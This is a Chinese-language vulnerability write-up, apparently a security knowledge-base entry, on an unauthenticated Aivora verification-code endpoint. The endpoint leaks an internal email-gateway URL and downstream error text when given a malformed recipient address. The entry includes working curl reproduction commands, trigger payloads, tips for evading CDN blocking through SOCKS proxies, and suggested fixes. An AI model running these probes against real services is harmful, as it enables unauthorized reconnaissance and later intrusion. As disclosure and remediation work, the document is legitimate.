# Aivora partner-auth send_verification_code：匿名错误回显泄露内网邮件网关完整 URL 与下游 400 原文

## 一、结论

`POST https://ws.aivora.com/partners/api/auth/send_verification_code`
（`Host: ws.aivora.com` + `X-Forwarded-Host: api.aivora.com`，partner 白名单端点，**免认证**）

当请求体里的 `account` 是**非法收件人**（最省事的形态：在合法邮箱尾部多一个 `'`）时，
partner-auth 把内网下游 email-gateway 的调用异常**原样透传**给匿名调用方：

- HTTP 状态仍是 `200`
- 长度 `212B`
- body 内含下游**完整 URL**：`http://email-gateway:8080/send/custom`
- 以及下游 email-gateway 的 **400 响应原文**（拼在错误消息里）

对照：同一个体、同一信道下换成合法收件人，返回 `200 / 35B` 正常成功体。

> 等级：low。泄露内网服务名 / 端口 / 请求路径 + 下游错误体；
> **未泄露**任何凭据、token、用户数据；下游 host 与 path 服务端硬编码，不可改写，故不是 SSRF。

## 二、前置条件

1. HTTPS 可达 `ws.aivora.com`（已知边缘 `104.166.162.40/42/44/183/185/187`）。
2. 零 token / 零 Cookie / 零签名 / 无极验。
3. `password` 字段任意 64 位 sha256 十六进制即可。
4. 需要一条能过 CDN 的出口：直连出口常被 429，建议 socks4a/socks5h 出口 + `--resolve` 钉边缘。
5. 本机有 TUN / fake-IP / 全局代理时，必须显式 `-x` + `--resolve`（socks4a 才在代理侧解析域名），
   否则可能拿到代理拦截页或打到 CDN 假边缘。

## 三、复现（两枪）

公共信道/头部：

```
curl.exe -sS -k --noproxy '*' \
  -x socks4a://<出口>:4145 \
  --resolve ws.aivora.com:443:<边缘IP> \
  -H 'Host: ws.aivora.com' \
  -H 'X-Forwarded-Host: api.aivora.com' \
  -H 'platform: ANDROID' \
  -H 'Content-Type: application/json' \
  -H 'exchange-device-id: <随机串>' \
  --data-binary @body.json \
  https://ws.aivora.com/partners/api/auth/send_verification_code
```

### 枪 1：正控（handler 匿名可达且正常发码）

```json
{
  "account": "<自控可读邮箱>",
  "password": "<64位随机sha256>",
  "verificationType": "LoginCodeValidate",
  "messageType": "EMAIL",
  "language": "en_US"
}
```

期望：

```
HTTP 200
Content-Length: 35
{"code":200,"msg":null,"data":null}
```

### 枪 2：触发错误回显（收件人非法）

```json
{
  "account": "<任意本地部分>@aivora.com'",
  "password": "<64位随机sha256>",
  "verificationType": "LoginCodeValidate",
  "messageType": "EMAIL",
  "language": "en_US"
}
```

> 关键就是末尾那个单引号。也可以用其他非法形态：第二个 `@`、空格、尖括号、display-name。
> **不要**用逗号分隔两个合法地址——那是正常受理路径，回 35B，不触发。

期望：

```
HTTP 200
Content-Length: 212
{"msg":"500 Internal Server Error on POST request for \"http://email-gateway:8080/send/custom\": \"{\"code\":-...<下游 400 原文>...}","code":500,...}
```

## 四、判据

同时满足才算成立：

1. 枪 1 合法收件人 → `200 / 35B`，证明端点匿名可达并走真实发码逻辑；
2. 枪 2 非法收件人 → `200 / 212B`，体内出现 `http://email-gateway:8080/send/custom`；
3. 体内还带下游 400 响应原文（不是本地抛出的通用错误）。

只出现 35B 说明入参仍被下游当合法收件人受理了，错误分支没走到；
只出现 212B 但无内网 URL，说明命中的是其他错误层（例如 JSON 解析），需复核入参形态。

## 五、影响边界

**可得到**
- 内网服务名 `email-gateway`、端口 `8080`、请求路径 `/send/custom`；
- 下游 400 响应体原文（可作内网服务指纹）；
- 一个稳定的「内网服务名 → host:port/path」命名来源，供 SSRF、内网横向、Host 伪造作为目标名使用。

**得不到**
- 任何凭据 / token / 用户数据；
- 改写下游 host 或 path（服务端硬编码，详见 KB #1034）；
- 不构成 SSRF（无可控目标地址）。

## 六、失败常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 401/403，或 42B `Token cannot be empty` | 漏了 `Host: ws.aivora.com` / `X-Forwarded-Host: api.aivora.com`，或打到了 JWT 门后路径 |
| 404 / 548B | 边缘 nginx 未路由（路径不对或被归一化），核对精确路径 |
| 429 / `Access denied` | CDN 按出口封，换 socks 出口 |
| 200 / 35B（本应 212B） | 收件人仍被判为合法，换更明显的非法形态（尾部单引号最稳） |
| 200 / 212B 但无内网 URL | 命中了别的错误分支（如 Jackson 绑定），复核入参 |
| `--resolve` 不生效 | 本机 TUN / fake-IP → 加 `--noproxy '*'` 或改 socks4a/socks5h 出口 |

## 七、关联条目（先读再动手，避免重复试错）

- **KB #1024**：同端点免认证收件人列表注入 / 邮件中继（medium）。其阴性对照表里的
  `212B`（下游 email-gateway 400）即本条现象，但那一条的正面主张是「群发/内容回显」，不是内网泄露。
- **KB #1034**：同端点 `messageType` 二值枚举 `[SMS, EMAIL]` 负面情报；
  `SMS` 分支会把 `http://sms-gateway:8080/v1/smsSend` 的 404 原文拼进 500 信封（200/122B）。
  该条已判定内网 gateway 发现原语不可再扩展，本条只是把已有的 `EMAIL` 分支回显写成可复现正面条目。

## 八、修复建议

1. 服务端对下游调用异常做统一收敛：对外只回固定错误码与通用文案，绝不拼接下游 URL 与响应体。
2. 收件人在进入 email-gateway 之前做严格 RFC5322 校验（单地址、拒绝引号/空格/尖括号/display-name）。
3. 发码接口加频控与验证码，避免被当作低成本探测/骚扰入口。